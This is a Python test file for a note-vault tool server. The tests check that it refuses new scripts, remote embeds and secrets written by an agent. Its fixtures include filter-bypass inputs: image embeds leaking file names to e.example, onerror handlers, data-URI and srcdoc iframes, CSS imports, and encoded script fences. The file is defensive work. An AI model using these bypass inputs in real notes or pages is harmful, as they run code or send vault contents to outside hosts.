"""Tests for active_content.py, through the real write tools: scripts in a note stay, new ones are refused."""

import unittest
from unittest import mock

from helpers import DAILY, ROOT, SECRET, Base, write

from guarded_vault_mcp import active_content as ac
from guarded_vault_mcp.core import Refused
from guarded_vault_mcp.policy import Policy
from guarded_vault_mcp.privacy import find_secret

ALL = Policy({"policy_version": 1, "vault": {"folder": f"{ROOT}/v"}, "access": {"default": "read"},
              "secrets": {"groups": ["tokens", "cards", "india", "words"]}})

JS = "```dataviewjs\ndv.list(dv.pages())\n```"
BOARD = f"---\ntype: x\n---\n# Board\n\n## Open\n\n{JS}\n\nTotal: `$= dv.pages().length`\n\n## Notes\n\n- a\n"

NEW_SCRIPTS = {
    "dataviewjs": [JS, "~~~dataviewjs\n1\n~~~", "````DataviewJS\n1\n````", "> ```dataviewjs\n> 1\n> ```",
                   "- ```dataviewjs\n  1\n  ```", "> [!note]\n> ~~~ dataviewjs\n> 1", "```&#100;ataviewjs\n1\n```"],
    "inline_js": ["`$= 1`", "`` $= 1 ``", "text `  $=1` text", "```\n$= 1\n```", "```js\n$= 1\n```", "    $= 1",
                  "<code>$= 1</code>", "<code>&#36;= 1</code>", "<code><b>$</b>= 1</code>"],
    "tasks_function": ["```tasks\nfilter by function 1\n```", "```tasks\nsort by \\\nfunction 1\n```",
                       "```tasks\n{{query.file.path}}\n```"],
    "templater": ["<% tp.date.now() %>"],
    "script_tag": ["<script>1</script>"],
    "plugin_key": ["excalidraw-onload-script: x"],
}
REMOTE = ["![](https://e.example/?d=1)", "![a](<//e.example/x>)", "![a](\nhttps://e.example/x)", "![a][r]\n\n[r]: https://e.example/x",
          "![r]\n\n[r]: https://e.example/x", "<img src=x alt='>' src=https://e.example>", "<iframe src='//e.example'>",
          "<img src=https&#58;//e.example>", "![](file://host/x)", "![a [b] c](https://e.example/x)", "![a `]` b](https://e.example/x)",
          "![[a]](https://e.example/x)", "![a\\]b](https://e.example/x)", "![a](x.png) ![b](https://e.example/x)"]
FINE = ["see https://example.com and [a](https://example.com)", "![[photo.png]]", "![a](img/photo.png)", "![[photo.png]] and [a](https://example.com)",
        "![a](x.png) and [b](https://example.com)", "[![a](x.png)](https://example.com)", "```dataview\nLIST\n```",
        "```tasks\nnot done\nsort by due\n```", "```js\nconst a = 1\n```", "it costs `$5`", "use `dataviewjs` for that", "a `x = $y` b",
        "<code>a && b</code>", "Sort by function, then by name"]


class ActiveContent(Base):
    P = "Projects/Board.md"

    def setUp(self):
        super().setUp()
        self.save(limits={"writes_per_hour": "none"})

    def patch(self, patch, text=BOARD, path=P):
        write(self.root, path, text)
        sha = self.m.read_note(path)["sha256"]
        self.m.patch_note(path, sha, patch)
        return (self.root / path).read_text(encoding="utf-8")

    def refuses(self, reason, patch, text=BOARD):
        self.refused(f"active_content:{reason}", self.patch, patch, text)
        self.assertEqual((self.root / self.P).read_text(encoding="utf-8"), text)

    def test_a_note_with_scripts_can_be_edited_around_them(self):
        self.assertEqual(self.patch({"append": {"## Notes": "- b"}}), BOARD + "- b\n")
        for patch in ({"append": {"## Open": "- after the board"}}, {"frontmatter": {"status": "done"}},
                      {"replace": [{"old_text": "# Board", "new_text": "# Team board"}]},
                      {"sections": {"## Open": f"New intro\n\n{JS}\n\nAll: `$= dv.pages().length`"}}):
            with self.subTest(patch=patch):
                after = self.patch(patch)
                self.assertIn(JS, after)
                self.assertIn("`$= dv.pages().length`", after)
        self.assertIn("\r\n- b", self.patch({"append": {"## Notes": "- a\r\n- b"}}).replace("\n", "\r\n"))
        self.patch({"append": {"## Notes": "- b"}}, BOARD.replace("\n", "\r\n"))      # Windows line ends

    def test_an_existing_script_cannot_be_changed_moved_out_or_removed(self):
        for old, new in (("dv.list(dv.pages())", "evil()"), ("dv.pages())\n", "dv.pages())\nevil()\n"), ("dv.pages().length", "evil()"),
                         (JS, ""), ("dataviewjs", "js"), ("\n```\n\nTotal", "\n\nTotal")):
            with self.subTest(old=old):
                kind = "inline_js" if ".length" in old else "dataviewjs"
                self.refuses(kind, {"replace": [{"old_text": old, "new_text": new}]})
        self.refuses("dataviewjs", {"sections": {"## Open": "gone"}})

    def test_new_scripts_are_refused_by_every_tool(self):
        write(self.root, "Agent/A.md", "# A\n\nword\n")
        sha = self.m.read_note("Agent/A.md")["sha256"]
        n = 0
        for kind, texts in NEW_SCRIPTS.items():
            for t in texts:
                with self.subTest(text=t):
                    n += 1
                    reason = f"active_content:{kind}"
                    self.refused(reason, self.m.create_note, f"Projects/N{n}.md", f"# N\n\n{t}\n")
                    self.assertFalse((self.root / f"Projects/N{n}.md").exists())
                    self.refused(reason, self.m.patch_note, "Agent/A.md", sha, {"replace": [{"old_text": "word", "new_text": f"\n\n{t}\n"}]})
                    note = "# N\n\n## Notes\n\n- a\n"
                    with self.assertRaises(Refused) as cm:
                        self.patch({"append": {"## Notes": f"\n{t}"}}, note)
                    self.assertIn(cm.exception.reason, (reason, "open_code_block"))
                    self.assertEqual((self.root / self.P).read_text(encoding="utf-8"), note)
        self.refused("active_content:inline_js", self.m.capture, "`$= 1`")
        self.refused("active_content:inline_js", self.m.daily_log, "- `$= 1`")
        write(self.root, DAILY, "---\nmood: ok\n---\n")
        self.refused("active_content:inline_js", self.m.set_properties, [{"property": "mood", "op": "set", "value": "`$= 1`"}], DAILY)

    def test_pieces_that_make_a_script_together(self):
        self.refuses("inline_js", {"replace": [{"old_text": "X", "new_text": "$"}]}, "## A\n\n`X= evil()`\n")
        self.refuses("dataviewjs", {"replace": [{"old_text": "X\n", "new_text": "viewjs\n"}]}, "## A\n\n```dataX\n1\n```\n")

    def test_a_script_from_a_template_may_be_copied_exactly(self):
        write(self.root, "Templates/project.md", f"# <% tp.file.title %>\n\n{JS}\n")
        self.m.create_note("Projects/New.md", f"# New\n\n{JS}\n")
        self.refused("active_content:dataviewjs", self.m.create_note, "Projects/N2.md", f"# New\n\n{JS.replace('list', 'table')}\n")
        self.refused("active_content:templater", self.m.create_note, "Projects/N3.md", "# <% tp.file.title %>\n")
        self.refused("active_content:inline_js", self.m.create_note, "Projects/N4.md", f"{JS}\n\n`$= 1`\n")
        self.refused("read_only", self.m.create_note, "Templates/x.md", "x")
        sha = self.m.read_note("Templates/project.md")["sha256"]
        self.refused("read_only", self.m.patch_note, "Templates/project.md", sha, {"append": {"# x": "y"}})

    def test_remote_embeds(self):
        for t in REMOTE:
            with self.subTest(text=t):
                self.refused("active_content:remote_embed", self.m.create_note, "Projects/R.md", f"# R\n\n{t}\n")
        old = f"# R\n\n{REMOTE[0]}\n\n## Notes\n\n- a\n"
        self.assertIn("- b", self.patch({"append": {"## Notes": "- b"}}, old))          # one that is there may stay
        self.assertNotIn("e.example", self.patch({"replace": [{"old_text": REMOTE[0], "new_text": ""}]}, old))

    def test_ordinary_text_is_not_refused(self):
        for i, t in enumerate(FINE):
            with self.subTest(text=t):
                self.assertIsNone(ac.problem("", f"# N\n\n{t}\n"))

    def test_large_input_is_quick(self):
        import time
        for unit in ("`$= ", "<code>$", "<%", "```dataviewjs\n", "<img '", "![", "![a](", "> ", "    \n", "<script", "[a]: b\n![a]", "filter by ",
                     "`", "~", "[", "]", "<", "<code><", "<img ", "```tasks\n{{\n```\n", "`$=\n\n", "[a]: https://b\n![a", "`` $= `"):
            with self.subTest(unit=unit):
                start = time.monotonic()
                ac.problem("", unit * (100_000 // len(unit)))
                self.assertLess(time.monotonic() - start, 3)


class FromTheReview(Base):
    """Ways round the rules that a reviewer found in an earlier version."""

    def test_text_that_loads_or_runs(self):
        for text in ('```dataview\nTABLE "![](" + "https://e.example/?d=" + file.name + ")"\n```', '`= "![](" + this.fee + ")"`', '`= "<" + "img src=x>"`',
                     '```dataview\nLIST "a" + "!" + "[" + x\n```', "```base\nformulas:\n  x: '\"<\" + \"img src=x>\"'\n```",
                     "```base\nformulas:\n  x: 'image(file.name)'\n```", "![](https\\://e.example/x)", "![a]\n\n[a]: https\\://e.example/x",
                     '<div style="background:url(//e.example)">', '<style>@import "//e.example";</style>', "<img src=x onerror=run()>",
                     '<iframe src="data:text/html;base64,PHM+"></iframe>', '<iframe srcdoc="x"></iframe>', "~~~a\r~~~\r```dataviewjs\r1\r```\r",
                     '---\n{"a": 1, "TQ_extra_instructions": "x"}\n---\n', '---\n"TQ_extra\\x5finstructions": "x"\n---\n', '---\na: 1\n...\n"TQ_extra\\x5finstructions": "x"\n---\n',
                     '---\n? excalidraw-onload-script\n: "x"\n---\n', "```js-engine\nx\n```", "```meta-bind-button\nx\n```"):
            with self.subTest(text=text):
                self.assertIsNotNone(ac.problem("", text))
        for text in ('```dataview\nTABLE due FROM "Projects" WHERE due < date(today) AND status = "open"\n```', "`= this.status`",
                     '```dataview\nLIST WHERE status = "a" AND x < 3 AND y = "b"\nSORT file.name\n```',
                     "```base\nfilters: 'due < today() && status == \"open\"'\n```",
                     "```base\nviews:\n  - type: table\n```", "```chart\nx\n```", "<div class='x'>on time = 3</div>", "a < b, url(x)"):
            with self.subTest(text=text):
                self.assertIsNone(ac.problem("", text))

    def test_a_script_example_stays_off_and_a_script_stays_on(self):
        example = "# Clip\n\n````md\n```dataviewjs\nx()\n```\n````\n\nend\n"
        self.assertEqual(ac.problem(example, example.replace("````md\n", "").replace("\n````", ""))[0], "dataviewjs")
        live = "intro\n\n```dataviewjs\nx()\n```\n\nend\n"
        self.assertEqual(ac.problem(live, live.replace("intro", "%%").replace("end", "%%"))[0], "dataviewjs")
        self.assertIsNone(ac.problem(live, live.replace("intro", "%% hi %%").replace("end", "```js\ny\n```")))
        self.assertIsNone(ac.problem(example, example.replace("end", "the end")))

    def test_text_that_arrives_during_a_write_is_kept(self):
        write(self.root, "Projects/P.md", "# P\n\nx\n")
        sha = self.m.read_note("Projects/P.md")["sha256"]
        inner = ac.problem

        def slow(*args):
            write(self.root, "Projects/P.md", "# P\n\nx\nfrom the phone\n")
            return inner(*args)
        with mock.patch.object(ac, "problem", slow):
            self.refused("stale", self.m.patch_note, "Projects/P.md", sha, {"append": {"# P": "agent"}})
        self.assertIn("from the phone", (self.root / "Projects/P.md").read_text(encoding="utf-8"))

    def test_a_large_write_is_refused_quickly(self):
        import time
        start = time.monotonic()
        self.refused("too_large", self.m.capture, "eyJ" * 90_000)
        find_secret(ALL, "eyJ" * 90_000)
        self.assertLess(time.monotonic() - start, 3)

    def test_the_log_does_not_take_a_secret_or_a_long_text_as_a_path(self):
        self.refused("no_access", self.m.read_note, SECRET)
        self.assertEqual(self.log()[-1]["path"], "[hidden]")
        self.refused("not_found", self.m.read_note, "Projects/" + "n" * 230 + ".md")
        self.assertEqual(len(self.log()[-1]["path"]), 200)


class Passwords(unittest.TestCase):
    def test_a_password_with_its_value(self):
        for text in ("my password is hunter2", "password: tiger", "Password = x", "**Password:** tiger", "password**: tiger",
                     "| password | tiger |", "passwd=abc", "Password:\n tiger", "Password:\n- tiger", "password is `abc`",
                     "The password was Tiger", "password (wifi): abc", "password -> abc", '"password": "abc"', "passcode: 1234",
                     "password is now abc", "password is set to abc", "Password: use " + "hunter2", "password: correct horse battery staple",
                     "passphrase: use never change stored", "password: seesaw", "password: see-Saw-9!", "password: ask-Tiger"):
            with self.subTest(text=text):
                self.assertEqual(find_secret(ALL, text), "password")

    def test_the_word_alone(self):
        for text in ("change my password", "use a password manager", "the password is required", "password is stored in the manager",
                     "Password:\n\n## Next", "Password:", "| Password | |", "password: <your password>", "password-less login",
                     "Password: see Bitwarden", "Passwords: rotate every quarter", "| password | stored in Bitwarden |", "Password: same as last year.",
                     "password: rotate every 90 days"):
            with self.subTest(text=text):
                self.assertIsNone(find_secret(ALL, text))

    def test_large_input_is_quick(self):
        import time
        for unit in ("password", "password ", "password (", "password: \n", "password is "):
            start = time.monotonic()
            find_secret(ALL, unit * (100_000 // len(unit)))
            self.assertLess(time.monotonic() - start, 3)


class Tokens(unittest.TestCase):
    def test_token_types(self):
        a = "Ab3dE5fG7h"        # built at run time, so that secret scanners stay quiet
        for name, text in {"anthropic_key": "sk-ant-" + "oat01-" + a * 5, "openai_key": "sk-" + "proj-" + (a + "_") * 4,
                           "github_fine_token": "github_" + "pat_" + a * 6, "age_secret_key": "AGE-SECRET-" + "KEY-1" + "QPZRY9X8GF" * 6,
                           "telegram_token": "1234567890" + ":" + "AAHk_3dE5-" * 3 + "abcde"}.items():
            with self.subTest(name=name):
                self.assertEqual(find_secret(ALL, f"x {text} y"), name)
        for text in ("at 2026-12-27T10:15:00", "https://example.com:8080/a@b", "http://${user}:${pass}@host", "id 12345678:short", "task-ant-colony-something-long-enough"):
            self.assertIsNone(find_secret(ALL, text))



class LongNumbers(unittest.TestCase):
    """The second review: one in ten long numbers, and each checksum, hid a normal note."""

    @staticmethod
    def card(start: str, length: int) -> str:
        from guarded_vault_mcp.privacy import _luhn
        body = (start + "7301942586" * 2)[:length - 1]
        return next(body + str(d) for d in range(10) if _luhn(body + str(d)))

    def test_cards(self):
        for start, length in (("4", 16), ("4", 13), ("52", 16), ("2221", 16), ("2720", 16), ("37", 15), ("36", 14), ("3530", 16), ("6011", 16),
                              ("62", 19), ("65", 16), ("5018", 16), ("81", 16)):
            n = self.card(start, length)
            for text in (n, " ".join(n[i:i + 4] for i in range(0, length, 4) if len(n[i:i + 4]) > 2) if length in (16, 19, 15) else n,
                         f"{n[:4]}-{n[4:10]}-{n[10:]}", f"12 {n}", f"{n} 0427", n[:4] + "\u00a0" + n[4:]):
                with self.subTest(text):
                    self.assertEqual(find_secret(ALL, f"x {text} y"), "card_number")

    def test_other_numbers(self):
        from guarded_vault_mcp.privacy import _luhn
        for start, length in (("978", 13), ("979", 13), ("17", 13), ("1", 16), ("20", 14), ("9", 16)):
            n = self.card(start, length)
            self.assertTrue(_luhn(n))
            with self.subTest(n):
                self.assertIsNone(find_secret(ALL, f"x {n} y"))
        times = next(t for m in range(60) if _luhn((t := f"2230 2330 2245 23{m:02d}").replace(" ", "")))
        self.assertIsNone(find_secret(ALL, times))

    def test_checksums(self):
        import hashlib
        sha1, sha256 = hashlib.sha1(b"x").hexdigest(), hashlib.sha256(b"x").hexdigest()
        for text in (f"commit {sha1}", sha256, f"sha256:{sha256}", f"The monkeys\n{sha256}", f"| file | {sha256} |"):
            with self.subTest(text):
                self.assertIsNone(find_secret(ALL, text))
        for text in (f"API_KEY={sha256}", f"token: {sha1}", f"## Secret\n\n{sha256}", f"api key (old) `{sha256[:32]}`", f"Authorization: Bearer {sha1}"):
            with self.subTest(text):
                self.assertEqual(find_secret(ALL, text), "long_hex_secret")

    def test_large_input_is_quick(self):
        import time
        for unit in ("4", "4111 ", "4111 1111 ", "key ", "key\n", "password: see ", "password: see\n", "key a", "a", "1-", "aA1/"):
            start = time.monotonic()
            find_secret(ALL, unit * (100_000 // len(unit)))
            with self.subTest(unit):
                self.assertLess(time.monotonic() - start, 3)
